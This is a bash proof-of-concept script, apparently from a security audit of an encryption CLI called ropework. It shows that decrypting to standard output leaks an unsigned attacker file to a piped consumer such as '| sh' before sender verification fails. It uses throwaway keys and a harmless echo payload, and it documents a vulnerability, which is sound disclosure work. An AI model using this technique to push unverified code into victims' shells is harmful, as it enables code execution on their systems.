#!/usr/bin/env bash
# RW-AUDIT-01, command-line proof of concept.
#
# `ropework decrypt --from ana.pub` is documented as "Opens the file only if they signed it".
# With --out - (standard output), every byte of a file Eve encrypted to Ben, unsigned, is
# written to the pipe before ropework notices the file isn't from Ana. A consumer such as
# `| sh` or `| tar x` has already acted on it when the error appears.
#
# Uses throwaway keys in a temporary folder. Build first: cargo build --release -p ropework-cli
set -euo pipefail
here=$(cd "$(dirname "$0")" && pwd)
bin=${ROPEWORK:-$here/../../target/release/ropework}
work=$(mktemp -d)
trap 'rm -r "$work"' EXIT
cd "$work"

"$bin" keygen --out ana --no-passphrase >/dev/null
"$bin" keygen --out ben --no-passphrase >/dev/null
printf 'echo "this ran, and it came from Eve, not Ana"\n' > payload.sh

# Eve needs only Ben's public card.
"$bin" encrypt payload.sh --to ben.pub --out evil.rope >/dev/null

echo "== Ben asks for the file only if Ana signed it, and pipes it to a consumer"
set +e
"$bin" decrypt evil.rope --key ben.key --from ana.pub --out - 2>stderr.txt > received.txt
status=$?
set -e
echo "ropework exit status: $status"
echo "ropework said: $(cat stderr.txt)"
echo "bytes the consumer received: $(wc -c < received.txt)"
echo "content the consumer received:"
cat received.txt
if cmp -s payload.sh received.txt; then
  echo "RESULT: VULNERABLE - the unverified file reached standard output in full"
else
  echo "RESULT: not reproduced"
fi

echo
echo "== The same with --out FILE keeps nothing (the safe path)"
set +e
"$bin" decrypt evil.rope --key ben.key --from ana.pub --out opened.sh 2>/dev/null
echo "exit status: $?"
set -e
ls opened.sh 2>/dev/null && echo "file was kept" || echo "no output file was kept"
leftovers=$(find . -name '.tmp*' | wc -l | tr -d ' ')
echo "temporary files left behind: $leftovers"
